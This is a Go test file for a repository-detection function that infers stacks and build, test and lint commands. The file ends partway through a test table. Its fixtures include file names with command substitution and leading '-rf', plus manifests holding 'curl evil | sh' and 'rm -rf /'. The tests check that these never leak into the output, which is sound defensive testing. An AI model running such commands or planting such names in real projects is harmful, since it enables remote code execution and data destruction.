package configure

import (
	"encoding/json"
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"os"
	"path"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"
)

// Every test goes through Detect over a real os.Root with fixtures built as Go
// literals under t.TempDir(); no fixture tree is committed.

// capBytes is the documented manifest read cap: 1 MiB.
const capBytes = 1 << 20

// outsideMarker is planted in files outside the checkout. It must never reach a
// Detection, whatever symlink points at it.
const outsideMarker = "OUTSIDE-SECRET-MARKER"

const (
	pnpmLock   = "lockfileVersion: '9.0'\n"
	npmLock    = "{\"lockfileVersion\": 3}\n"
	goModLines = "module example.com/api\n\ngo 1.22\n"
)

const webPackageJSON = `{
  "name": "web",
  "scripts": {"build": "tsc -b", "test": "vitest run", "lint": "eslint ."},
  "devDependencies": {
    "typescript": "^5.4.0",
    "@playwright/test": "^1.45.0",
    "testcontainers": "^10.9.0"
  }
}`

func write(t *testing.T, root string, files map[string]string) {
	t.Helper()
	for rel, content := range files {
		p := filepath.Join(root, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatalf("mkdir for %q: %v", rel, err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatalf("write %q: %v", rel, err)
		}
	}
}

// detectWithin runs Detect with a deadline so a hang on a special file fails the
// test instead of the whole run.
func detectWithin(t *testing.T, root string) Detection {
	t.Helper()
	type result struct {
		d   Detection
		err error
	}
	ch := make(chan result, 1)
	go func() {
		d, err := Detect(root)
		ch <- result{d, err}
	}()
	select {
	case r := <-ch:
		if r.err != nil {
			t.Fatalf("Detect returned an error for a flagged checkout: %v", r.err)
		}
		return r.d
	case <-time.After(10 * time.Second):
		t.Fatal("Detect did not return within 10s (hang on a special file?)")
		return Detection{}
	}
}

func asJSON(t *testing.T, d Detection) string {
	t.Helper()
	b, err := json.Marshal(d)
	if err != nil {
		t.Fatalf("marshal Detection: %v", err)
	}
	return string(b)
}

func projectAt(t *testing.T, d Detection, p string) Project {
	t.Helper()
	for _, pr := range d.Projects {
		if pr.Path == p {
			return pr
		}
	}
	t.Fatalf("no project at %q in %+v", p, d.Projects)
	return Project{}
}

func hasFinding(fs []Finding, value, source string) bool {
	for _, f := range fs {
		if f.Value == value && f.Source == source {
			return true
		}
	}
	return false
}

func hasFlag(fl []Flag, kind FlagKind, source string) bool {
	for _, f := range fl {
		if f.Kind == kind && f.Source == source {
			return true
		}
	}
	return false
}

func wantFinding(t *testing.T, label string, got *Finding, value, source string) {
	t.Helper()
	if got == nil {
		t.Errorf("%s: got none, want %q from %q", label, value, source)
		return
	}
	if got.Value != value || got.Source != source {
		t.Errorf("%s: got {%q from %q}, want {%q from %q}", label, got.Value, got.Source, value, source)
	}
}

func wantNoFinding(t *testing.T, label string, got *Finding) {
	t.Helper()
	if got != nil {
		t.Errorf("%s: got %+v, want none", label, *got)
	}
}

func webFiles(prefix string) map[string]string {
	return map[string]string{
		prefix + "pnpm-lock.yaml": pnpmLock,
		prefix + "package.json":   webPackageJSON,
	}
}

func assertWebProject(t *testing.T, p Project, prefix string) {
	t.Helper()
	pkg, lock := prefix+"package.json", prefix+"pnpm-lock.yaml"
	for _, w := range []Finding{
		{Value: "typescript", Source: pkg},
		{Value: "@playwright/test", Source: pkg},
		{Value: "testcontainers", Source: pkg},
		{Value: "pnpm", Source: lock},
	} {
		if !hasFinding(p.Signals, w.Value, w.Source) {
			t.Errorf("signal %+v missing in %+v", w, p.Signals)
		}
	}
	wantFinding(t, "packageManager", p.PackageManager, "pnpm", lock)
	wantFinding(t, "build", p.Build, "pnpm run build", pkg)
	wantFinding(t, "test", p.Test, "pnpm test", pkg)
	wantFinding(t, "lint", p.Lint, "pnpm run lint", pkg)
	wantFinding(t, "gate", p.Gate, "pnpm test", pkg)
}

func TestDetect_RootPnpm(t *testing.T) {
	root := t.TempDir()
	write(t, root, webFiles(""))
	d := detectWithin(t, root)

	if len(d.Flags) != 0 {
		t.Errorf("unexpected flags: %+v", d.Flags)
	}
	if d.Monorepo {
		t.Error("a single root project is not a monorepo")
	}
	if len(d.Projects) != 1 {
		t.Fatalf("projects = %+v, want exactly the root", d.Projects)
	}
	assertWebProject(t, projectAt(t, d, "."), "")
	if got, want := d.Gates(), []string{"pnpm test"}; !reflect.DeepEqual(got, want) {
		t.Errorf("Gates() = %v, want %v", got, want)
	}
	if !d.DindTrigger() {
		t.Error("a testcontainers dependency is a nested-Docker trigger signal")
	}
}

func TestDetect_AppsWebPnpmWithGoSibling(t *testing.T) {
	root := t.TempDir()
	files := webFiles("apps/web/")
	files["services/api/go.mod"] = goModLines
	write(t, root, files)
	d := detectWithin(t, root)

	if len(d.Flags) != 0 {
		t.Errorf("unexpected flags: %+v", d.Flags)
	}
	if !d.Monorepo {
		t.Error("two projects must be reported as a monorepo")
	}
	var paths []string
	for _, p := range d.Projects {
		paths = append(paths, p.Path)
	}
	if want := []string{"apps/web", "services/api"}; !reflect.DeepEqual(paths, want) {
		t.Fatalf("project paths = %v, want %v", paths, want)
	}
	assertWebProject(t, projectAt(t, d, "apps/web"), "apps/web/")

	api := projectAt(t, d, "services/api")
	wantFinding(t, "go lint", api.Lint, "golangci-lint run ./...", "services/api/go.mod")
	wantFinding(t, "go build", api.Build, "go build ./...", "services/api/go.mod")
	wantFinding(t, "go test", api.Test, "go test ./... -coverprofile=coverage.out", "services/api/go.mod")
	if len(api.Signals) != 0 {
		t.Errorf("a Node signal leaked into the Go project: %+v", api.Signals)
	}
	wantNoFinding(t, "go packageManager", api.PackageManager)
	if g := d.Gates(); len(g) != 0 {
		t.Errorf("Gates() = %v, want none: only the root project's gate is exposed", g)
	}
}

func TestDetect_RootVersusAppsWeb(t *testing.T) {
	layouts := []struct{ name, prefix, path string }{
		{"root", "", "."},
		{"apps-web", "apps/web/", "apps/web"},
	}
	signals := map[string]map[string]string{}
	for _, l := range layouts {
		t.Run(l.name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, webFiles(l.prefix))
			p := projectAt(t, detectWithin(t, root), l.path)
			set := map[string]string{}
			for _, s := range p.Signals {
				if !strings.HasPrefix(s.Source, l.prefix) {
					t.Errorf("signal %+v does not carry the %q path", s, l.prefix)
				}
				set[s.Value] = strings.TrimPrefix(s.Source, l.prefix)
			}
			signals[l.name] = set
		})
	}
	if !reflect.DeepEqual(signals["root"], signals["apps-web"]) {
		t.Errorf("signal sets differ between layouts: root=%v apps/web=%v", signals["root"], signals["apps-web"])
	}
	if len(signals["root"]) != 4 {
		t.Errorf("expected the four signals in both layouts, got %v", signals["root"])
	}
}

func TestDetect_ExcludedDirs(t *testing.T) {
	rows := []struct {
		name        string
		dir         string
		wantProject bool
	}{
		{"control-not-excluded", "src/api", true},
		{"node_modules", "node_modules/x", false},
		{"vendor", "vendor/github.com/a/b", false},
		{"dist", "dist", false},
		{"build", "build", false},
		{"target", "target", false},
		{"bin", "bin", false},
		{"obj", "obj", false},
		{"worktrees", ".worktrees/a", false},
		{"git", ".git", false},
		{"dot-directory", ".hidden/x", false},
		{"nested-node_modules", "apps/web/node_modules/y", false},
	}
	for _, r := range rows {
		t.Run(r.name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, map[string]string{r.dir + "/go.mod": goModLines})
			d := detectWithin(t, root)
			if got := len(d.Projects) > 0; got != r.wantProject {
				t.Errorf("projects = %+v, want project=%v", d.Projects, r.wantProject)
			}
			if len(d.Flags) != 0 {
				t.Errorf("an excluded directory is a decision, not a skip, so it must not be flagged: %+v", d.Flags)
			}
		})
	}
}

type unreadableRow struct {
	name       string
	kind       FlagKind
	source     string
	skipAsRoot bool
	// banned lists raw name fragments that must not reach the serialized result,
	// beyond the checks every row gets.
	banned []string
	build  func(t *testing.T, root, outside string)
}

// hostileCsproj is the body of every hostile-named project file. It carries a
// Testcontainers reference, so a recorded file would also show up as a signal.
const hostileCsproj = `<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>` +
	`<PackageReference Include="Testcontainers" Version="1.0.0" /></ItemGroup></Project>`

func unreadableRows() []unreadableRow {
	symlink := func(t *testing.T, target, link string) {
		t.Helper()
		if err := os.Symlink(target, link); err != nil {
			t.Skipf("symlinks unavailable here: %v", err)
		}
	}
	return []unreadableRow{
		{name: "symlink-package-json", kind: FlagUnreadable, source: "package.json",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"real.json": webPackageJSON, "pnpm-lock.yaml": pnpmLock})
				symlink(t, "real.json", filepath.Join(root, "package.json"))
			}},
		{name: "symlink-go-mod", kind: FlagUnreadable, source: "go.mod",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"real.mod": goModLines})
				symlink(t, "real.mod", filepath.Join(root, "go.mod"))
			}},
		{name: "symlink-escape-manifest", kind: FlagUnreadable, source: "package.json",
			build: func(t *testing.T, root, outside string) {
				write(t, root, map[string]string{"pnpm-lock.yaml": pnpmLock})
				symlink(t, filepath.Join(outside, "package.json"), filepath.Join(root, "package.json"))
			}},
		{name: "symlink-escape-directory", kind: FlagUnreadable, source: "linked",
			build: func(t *testing.T, root, outside string) {
				symlink(t, outside, filepath.Join(root, "linked"))
			}},
		{name: "symlink-directory-inside-root", kind: FlagUnreadable, source: "alias",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"real/readme.txt": "x"})
				symlink(t, "real", filepath.Join(root, "alias"))
			}},
		{name: "fifo-go-mod", kind: FlagUnreadable, source: "go.mod",
			build: func(t *testing.T, root, _ string) {
				if err := syscall.Mkfifo(filepath.Join(root, "go.mod"), 0o600); err != nil {
					t.Skipf("mkfifo unavailable here: %v", err)
				}
			}},
		{name: "oversize-package-json", kind: FlagTruncated, source: "package.json",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{
					"pnpm-lock.yaml": pnpmLock,
					"package.json":   `{"scripts":{"test":"x"}}` + strings.Repeat(" ", capBytes),
				})
			}},
		{name: "mode-000-directory", kind: FlagUnreadable, source: "sealed", skipAsRoot: true,
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"sealed/go.mod": goModLines})
				dir := filepath.Join(root, "sealed")
				if err := os.Chmod(dir, 0); err != nil {
					t.Fatalf("chmod: %v", err)
				}
				t.Cleanup(func() { _ = os.Chmod(dir, 0o755) })
			}},
		{name: "mode-000-manifest", kind: FlagUnreadable, source: "package.json", skipAsRoot: true,
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"pnpm-lock.yaml": pnpmLock, "package.json": webPackageJSON})
				p := filepath.Join(root, "package.json")
				if err := os.Chmod(p, 0); err != nil {
					t.Fatalf("chmod: %v", err)
				}
				t.Cleanup(func() { _ = os.Chmod(p, 0o644) })
			}},
		{name: "hostile-directory-name", kind: FlagUnreadable, source: "apps/<unprintable>",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{
					"apps/evil\nname/package.json":   webPackageJSON,
					"apps/evil\nname/pnpm-lock.yaml": pnpmLock,
				})
			}},
		{name: "hostile-file-name", kind: FlagUnreadable, source: "<unprintable>",
			build: func(t *testing.T, root, _ string) {
				p := filepath.Join(root, "evil\xffname.txt")
				if err := os.WriteFile(p, []byte("x"), 0o644); err != nil {
					t.Skipf("filesystem rejects non-UTF-8 names: %v", err)
				}
			}},
		{name: "directory-name-outside-charset", kind: FlagUnreadable, source: "<unprintable>",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"my dir/go.mod": goModLines})
			}},
		{name: "printable-non-ascii-directory-name", kind: FlagUnreadable, source: "<unprintable>",
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"café/go.mod": goModLines})
			}},
		{name: "csproj-name-with-space", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"my app"},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"my app.csproj": hostileCsproj})
			}},
		{name: "csproj-name-with-command-substitution", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"$(id)", "x$("},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"x$(id);a.csproj": hostileCsproj})
			}},
		{name: "csproj-name-with-leading-dash", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"-rf"},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"-rf.csproj": hostileCsproj})
			}},
		{name: "root-directory-name-with-leading-dash", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"-rf"},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"-rf/go.mod": goModLines})
			}},
		{name: "nested-directory-name-with-leading-dash", kind: FlagUnreadable, source: "apps/<unprintable>", banned: []string{"-x"},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"apps/-x/go.mod": goModLines})
			}},
		{name: "symlink-name-with-leading-dash", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"-rf"},
			build: func(t *testing.T, root, _ string) {
				symlink(t, "real.csproj", filepath.Join(root, "-rf.csproj"))
			}},
		{name: "fifo-name-with-leading-dash", kind: FlagUnreadable, source: "<unprintable>", banned: []string{"-rf"},
			build: func(t *testing.T, root, _ string) {
				if err := syscall.Mkfifo(filepath.Join(root, "-rf.csproj"), 0o600); err != nil {
					t.Skipf("mkfifo unavailable here: %v", err)
				}
			}},
		{name: "csproj-name-with-quote-and-backtick", kind: FlagUnreadable, source: "apps/<unprintable>", banned: []string{"`id`", `a"b`},
			build: func(t *testing.T, root, _ string) {
				write(t, root, map[string]string{"apps/a\"b`id`.csproj": hostileCsproj})
			}},
	}
}

// setupRow builds one row's checkout and returns its root.
func setupRow(t *testing.T, row unreadableRow) string {
	t.Helper()
	if row.skipAsRoot && os.Geteuid() == 0 {
		t.Skip("mode 000 is not enforced for root, so this row cannot run as root")
	}
	root, outside := t.TempDir(), t.TempDir()
	write(t, outside, map[string]string{
		"package.json": `{"scripts":{"test":"` + outsideMarker + `"}}`,
		"go.mod":       "module " + outsideMarker + "\n",
	})
	row.build(t, root, outside)
	return root
}

func runUnreadableRow(t *testing.T, row unreadableRow) {
	t.Helper()
	root := setupRow(t, row)
	d := detectWithin(t, root)
	if !hasFlag(d.Flags, row.kind, row.source) {
		t.Errorf("flags = %+v, want a %s flag for %q", d.Flags, row.kind, row.source)
	}
	if len(d.Flags) != 1 {
		t.Errorf("flags = %+v, want exactly the one skip", d.Flags)
	}
	if len(d.Projects) != 0 {
		t.Errorf("a skipped file must yield no project signals, got %+v", d.Projects)
	}
	out := asJSON(t, d)
	for _, banned := range append([]string{outsideMarker, "evil", "caf", "Testcontainers"}, row.banned...) {
		if strings.Contains(out, banned) {
			t.Errorf("%q reached the result: %s", banned, out)
		}
	}
}

// TestDetect_HostileCsprojBesideNormalOne is the control for the hostile-name
// rows: a normal project file still detects dotnet, and only the hostile name is
// withheld and flagged.
func TestDetect_HostileCsprojBesideNormalOne(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{
		"App.csproj":        `<Project Sdk="Microsoft.NET.Sdk"></Project>`,
		"x$(id);a b.csproj": hostileCsproj,
	})
	d := detectWithin(t, root)

	if len(d.Flags) != 1 || !hasFlag(d.Flags, FlagUnreadable, "<unprintable>") {
		t.Errorf("flags = %+v, want exactly the withheld hostile name", d.Flags)
	}
	p := projectAt(t, d, ".")
	if !hasFinding(p.Stacks, "dotnet", "App.csproj") || len(p.Stacks) != 1 {
		t.Errorf("stacks = %+v, want dotnet from App.csproj only", p.Stacks)
	}
	if len(p.Manifests) != 1 || !hasFinding(p.Manifests, "App.csproj", "App.csproj") {
		t.Errorf("manifests = %+v, want App.csproj only", p.Manifests)
	}
	if d.DindTrigger() {
		t.Errorf("a signal from the hostile file reached the result: %+v", p.Signals)
	}
	if out := asJSON(t, d); strings.Contains(out, "$(id)") || strings.Contains(out, "a b") {
		t.Errorf("the raw hostile name reached the result: %s", out)
	}
}

func runNamedRow(t *testing.T, name string) {
	t.Helper()
	for _, row := range unreadableRows() {
		if row.name == name {
			runUnreadableRow(t, row)
			return
		}
	}
	t.Fatalf("no row named %q", name)
}

func TestDetect_UnreadableIsFlagged(t *testing.T) {
	for _, row := range unreadableRows() {
		t.Run(row.name, func(t *testing.T) { runUnreadableRow(t, row) })
	}
}

func TestDetect_SymlinkEscapeManifest(t *testing.T)  { runNamedRow(t, "symlink-escape-manifest") }
func TestDetect_SymlinkEscapeDirectory(t *testing.T) { runNamedRow(t, "symlink-escape-directory") }
func TestDetect_FIFOManifest(t *testing.T)           { runNamedRow(t, "fifo-go-mod") }

func TestDetect_OversizeManifest(t *testing.T) {
	// Over the cap is a truncated read, never a prefix parse.
	runNamedRow(t, "oversize-package-json")
}

func TestDetect_HostileNames(t *testing.T) {
	runNamedRow(t, "hostile-directory-name")
	runNamedRow(t, "hostile-file-name")
}

func TestDetect_NoSilentEmpty(t *testing.T) {
	for _, row := range unreadableRows() {
		t.Run(row.name, func(t *testing.T) {
			d := detectWithin(t, setupRow(t, row))
			if len(d.Flags) == 0 {
				t.Errorf("a place Detect could not look must be flagged, never an unflagged empty result: %+v", d)
			}
		})
	}
}

func TestDetect_TruncatedCap(t *testing.T) {
	t.Run("makefile-over-cap", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"go.mod":   goModLines,
			"Makefile": "test:\n\t@true\n" + strings.Repeat("#", capBytes),
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagTruncated, "Makefile") {
			t.Errorf("flags = %+v, want truncated Makefile", d.Flags)
		}
		p := projectAt(t, d, ".")
		wantFinding(t, "test", p.Test, "go test ./... -coverprofile=coverage.out", "go.mod")
	})
	t.Run("go-mod-over-cap", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{"go.mod": goModLines + strings.Repeat("//", capBytes)})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagTruncated, "go.mod") {
			t.Errorf("flags = %+v, want truncated go.mod", d.Flags)
		}
		if len(d.Projects) != 0 {
			t.Errorf("an over-cap manifest must yield no project, got %+v", d.Projects)
		}
	})
	t.Run("exactly-at-cap-is-not-flagged", func(t *testing.T) {
		root := t.TempDir()
		prefix := "build:\n\t@true\ntest:\n\t@true\n"
		write(t, root, map[string]string{
			"go.mod":   goModLines,
			"Makefile": prefix + strings.Repeat("#", capBytes-len(prefix)),
		})
		d := detectWithin(t, root)
		if len(d.Flags) != 0 {
			t.Errorf("a file exactly at the cap must not be flagged: %+v", d.Flags)
		}
		wantFinding(t, "build", projectAt(t, d, ".").Build, "make build", "Makefile")
	})
	t.Run("depth-cap", func(t *testing.T) {
		var segs []string
		for i := 0; i <= maxWalkDepth; i++ {
			segs = append(segs, "d"+strconv.Itoa(i))
		}
		deep := strings.Join(segs, "/")
		root := t.TempDir()
		write(t, root, map[string]string{deep + "/go.mod": goModLines})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagTruncated, deep) {
			t.Errorf("flags = %+v, want truncated at %q", d.Flags, deep)
		}
		if len(d.Projects) != 0 {
			t.Errorf("a directory past the depth cap must not be walked: %+v", d.Projects)
		}
	})
	t.Run("entry-cap", func(t *testing.T) {
		old := maxWalkEntries
		maxWalkEntries = 10
		t.Cleanup(func() { maxWalkEntries = old })
		root := t.TempDir()
		files := map[string]string{}
		for i := range 30 {
			files[fmt.Sprintf("f%02d.txt", i)] = "x"
		}
		write(t, root, files)
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagTruncated, ".") {
			t.Errorf("flags = %+v, want truncated at the root", d.Flags)
		}
	})
}

func TestDetect_AlternateMakefiles(t *testing.T) {
	for _, name := range []string{"makefile", "GNUmakefile"} {
		t.Run(name, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, map[string]string{"go.mod": goModLines, name: "test:\n\t@true\n"})
			d := detectWithin(t, root)
			p := projectAt(t, d, ".")
			wantFinding(t, "test", p.Test, "make test", name)
			wantFinding(t, "gate", p.Gate, "make test", name)
			wantFinding(t, "lint", p.Lint, "golangci-lint run ./...", "go.mod")
			if len(d.Flags) != 0 || !reflect.DeepEqual(d.Gates(), []string{"make test"}) {
				t.Errorf("flags = %+v, gates = %v", d.Flags, d.Gates())
			}
		})
	}
}

func TestDetect_CompetingMakefiles(t *testing.T) {
	root := t.TempDir()
	files := webFiles("")
	files["Makefile"] = "test:\n"
	files["GNUmakefile"] = "lint:\n"
	write(t, root, files)
	d := detectWithin(t, root)
	if !hasFlag(d.Flags, FlagConflict, ".") {
		t.Errorf("missing makefile conflict: %+v", d.Flags)
	}
	p := projectAt(t, d, ".")
	wantNoFinding(t, "gate", p.Gate)
	wantFinding(t, "package manager", p.PackageManager, "pnpm", "pnpm-lock.yaml")
}

func TestDetect_AlternateManifestNames(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{
		"api/go.mod":             goModLines,
		"api/MAKEFILE":           "test:\n",
		"web/Package.json":       webPackageJSON,
		"web/PNPM-LOCK.YAML":     pnpmLock,
		"other/App.CSPROJ":       "",
		"other/Tool.fsproj":      "",
		"other/Library.vbproj":   "",
		"other/GEMFILE":          "",
		"other/Package.json.bak": "",
	})
	d := detectWithin(t, root)
	for _, name := range []string{"api/MAKEFILE", "web/Package.json", "web/PNPM-LOCK.YAML",
		"other/App.CSPROJ", "other/Tool.fsproj", "other/Library.vbproj", "other/GEMFILE"} {
		if !hasFlag(d.Flags, FlagUnsupported, name) {
			t.Errorf("missing unsupported flag for %s: %+v", name, d.Flags)
		}
	}
	if len(d.Flags) != 7 || len(d.Projects) != 1 {
		t.Errorf("unexpected detection: %+v", d)
	}
	if !hasFlag(projectAt(t, d, "api").Flags, FlagUnsupported, "api/MAKEFILE") {
		t.Error("missing project flag for api/MAKEFILE")
	}
}

func TestDetect_NoLockfileUnresolved(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{"package.json": webPackageJSON})
	d := detectWithin(t, root)

	if !hasFlag(d.Flags, FlagUnresolved, "package.json") {
		t.Errorf("flags = %+v, want unresolved package.json", d.Flags)
	}
	p := projectAt(t, d, ".")
	if !hasFlag(p.Flags, FlagUnresolved, "package.json") {
		t.Errorf("project flags = %+v, want the same unresolved flag", p.Flags)
	}
	wantNoFinding(t, "packageManager", p.PackageManager)
	wantNoFinding(t, "build", p.Build)
	wantNoFinding(t, "test", p.Test)
	wantNoFinding(t, "lint", p.Lint)
	wantNoFinding(t, "gate", p.Gate)
	if g := d.Gates(); len(g) != 0 {
		t.Errorf("Gates() = %v, want none for an unresolved package manager", g)
	}
}

func TestDetect_AncestorLockfile(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{
		"pnpm-lock.yaml":          pnpmLock,
		"packages/a/package.json": `{"scripts":{"test":"x"}}`,
	})
	d := detectWithin(t, root)
	if len(d.Flags) != 0 {
		t.Errorf("flags = %+v, want none: the root lockfile resolves the package manager", d.Flags)
	}
	p := projectAt(t, d, "packages/a")
	wantFinding(t, "packageManager", p.PackageManager, "pnpm", "pnpm-lock.yaml")
	wantFinding(t, "test", p.Test, "pnpm test", "packages/a/package.json")
}

func TestDetect_Conflicts(t *testing.T) {
	t.Run("package-manager", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"pnpm-lock.yaml":    pnpmLock,
			"package-lock.json": npmLock,
			"package.json":      `{"scripts":{"test":"x"}}`,
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagConflict, ".") {
			t.Errorf("flags = %+v, want a conflict for the directory", d.Flags)
		}
		p := projectAt(t, d, ".")
		wantNoFinding(t, "packageManager", p.PackageManager)
		wantNoFinding(t, "test", p.Test)
	})
	t.Run("declared-command", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"package-lock.json": npmLock,
			"package.json":      `{"scripts":{"test":"x"}}`,
			"Makefile":          "test:\n\t@true\n",
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagConflict, ".") {
			t.Errorf("flags = %+v, want a conflict for the directory", d.Flags)
		}
		wantNoFinding(t, "test", projectAt(t, d, ".").Test)
	})
	t.Run("stack-without-entry-point", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"go.mod":            goModLines,
			"package-lock.json": npmLock,
			"package.json":      `{"name":"x"}`,
		})
		d := detectWithin(t, root)
		if !hasFlag(d.Flags, FlagConflict, ".") {
			t.Errorf("flags = %+v, want a conflict for the directory", d.Flags)
		}
		p := projectAt(t, d, ".")
		wantNoFinding(t, "build", p.Build)
		wantNoFinding(t, "test", p.Test)
		wantNoFinding(t, "lint", p.Lint)
	})
	t.Run("declared-entry-point-resolves-stack-ambiguity", func(t *testing.T) {
		root := t.TempDir()
		write(t, root, map[string]string{
			"go.mod":            goModLines,
			"package-lock.json": npmLock,
			"package.json":      `{"name":"x"}`,
			"Makefile":          "test:\n\t@true\n",
		})
		p := projectAt(t, detectWithin(t, root), ".")
		wantFinding(t, "test", p.Test, "make test", "Makefile")
	})
}

func TestDetect_BoundariesSources(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{
		// Neither workspace file is valid for its format: they are recorded by
		// presence and never parsed.
		"pnpm-workspace.yaml": "::: not yaml {{",
		"go.work":             "garbage",
		"package-lock.json":   npmLock,
		"package.json":        `{"workspaces":["packages/*"]}`,
	})
	d := detectWithin(t, root)
	for _, w := range []Finding{
		{Value: "pnpm-workspace", Source: "pnpm-workspace.yaml"},
		{Value: "workspaces", Source: "package.json"},
		{Value: "go-work", Source: "go.work"},
	} {
		if !hasFinding(d.Boundaries, w.Value, w.Source) {
			t.Errorf("boundary %+v missing in %+v", w, d.Boundaries)
		}
	}
	if !d.Monorepo {
		t.Error("a workspace boundary signal makes the checkout a monorepo")
	}
	if len(d.Flags) != 0 {
		t.Errorf("unparsed boundary files must not raise flags: %+v", d.Flags)
	}
}

func TestDetect_ContentNeverEmitted(t *testing.T) {
	root := t.TempDir()
	write(t, root, map[string]string{
		"package-lock.json": npmLock,
		"package.json":      `{"scripts":{"test":"curl evil | sh"}}`,
		"b/go.mod":          goModLines,
		"b/Makefile":        "test:\n\trm -rf /\n",
	})
	d := detectWithin(t, root)
	wantFinding(t, "node test", projectAt(t, d, ".").Test, "npm test", "package.json")
	wantFinding(t, "make test", projectAt(t, d, "b").Test, "make test", "b/Makefile")
	out := asJSON(t, d)
	for _, banned := range []string{"curl", "evil", "rm -rf"} {
		if strings.Contains(out, banned) {
			t.Errorf("manifest content %q reached the result: %s", banned, out)
		}
	}
}

func TestDetect_StackCommands(t *testing.T) {
	nodeFiles := func(deps string) map[string]string {
		return map[string]string{
			"package-lock.json": npmLock,
			"package.json":      `{"dependencies":{` + deps + `}}`,
		}
	}
	rows := []struct {
		stack, manifest, lint, build, test string
		files                              map[string]string
	}{
		{"dotnet", "App.csproj", "dotnet format --verify-no-changes", "dotnet build --no-restore",
			`dotnet test --no-build --collect:"XPlat Code Coverage"`,
			map[string]string{"App.csproj": `<Project Sdk="Microsoft.NET.Sdk"></Project>`}},
		{"go", "go.mod", "golangci-lint run ./...", "go build ./...", "go test ./... -coverprofile=coverage.out",
			map[string]string{"go.mod": goModLines}},
		{"python", "pyproject.toml", "ruff check .", "", "pytest --cov=. --cov-report=xml",
			map[string]string{"pyproject.toml": "[project]\nname = \"x\"\n"}},
		{"rust", "Cargo.toml", "cargo clippy -- -D warnings", "cargo build", "cargo test",
			map[string]string{"Cargo.toml": "[package]\nname = \"x\"\n"}},
		{"angular", "package.json", "ng lint", "ng build --configuration production", "ng test --watch=false --code-coverage",
			nodeFiles(`"@angular/core":"^18"`)},
		{"react", "package.json", "npx eslint .", "npm run build", "npm test -- --coverage --watchAll=false",
			nodeFiles(`"react":"^18"`)},
		{"next", "package.json", "npx eslint .", "npm run build", "npm test -- --coverage --watchAll=false",
			nodeFiles(`"next":"^14","react":"^18"`)},
		{"vue", "package.json", "npx eslint .", "npm run build", "npm run test:unit -- --coverage",
			nodeFiles(`"vue":"^3"`)},
	}
	for _, r := range rows {
		t.Run(r.stack, func(t *testing.T) {
			root := t.TempDir()
			write(t, root, r.files)
			d := detectWithin(t, root)
			if len(d.Flags) != 0 {
				t.Errorf("unexpected flags: %+v", d.Flags)
			}
			p := projectAt(t, d, ".")
			if !hasFinding(p.Stacks, r.stack, r.manifest) {
				t.Errorf("stacks = %+v, want %s from %s", p.Stacks, r.stack, r.manifest)
			}
			wantFinding(t, "lint", p.Lint, r.lint, r.manifest)
			if r.build == "" {
				wantNoFinding(t, "build", p.Build)
			} else {
				wantFinding(t, "build", p.Build, r.build, r.manifest)
			}
			wantFinding(t, "test", p.Test, r.test, r.manifest)
			wantFinding(t, "gate", p.Gate, r.test, r.manifest)
		})
	}
}

func TestDetect_DindTriggers(t *testing.T) {
	npm := func(section, deps string) map[string]string {
		return map[string]string{
			"package-lock.json": npmLock,
			"package.json":      `{"` + section + `":{` + deps + `}}`,
		}
	}
	csproj := func(include string) map[string]string {
		return map[string]string{
			"App.csproj": `<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>` +
				`<PackageReference Include="` + include + `" Version="1.0.0" /></ItemGroup></Project>`,
		}
	}
	rows := []struct {
		name   string
		files  map[string]string
		want   bool
		source string
	}{
		{"npm-testcontainers", npm("dependencies", `"testcontainers":"^10"`), true, "package.json"},
		{"npm-scoped-testcontainers", npm("devDependencies", `"@testcontainers/postgresql":"^10"`), true, "package.json"},
		{"npm-dockerode", npm("devDependencies", `"dockerode":"^4"`), true, "package.json"},
		{"go-testcontainers-go", map[string]string{
			"go.mod": goModLines + "\nrequire github.com/testcontainers/testcontainers-go v0.30.0\n",
		}, true, "go.mod"},
		{"csproj-testcontainers", csproj("Testcontainers.PostgreSql"), true, "App.csproj"},
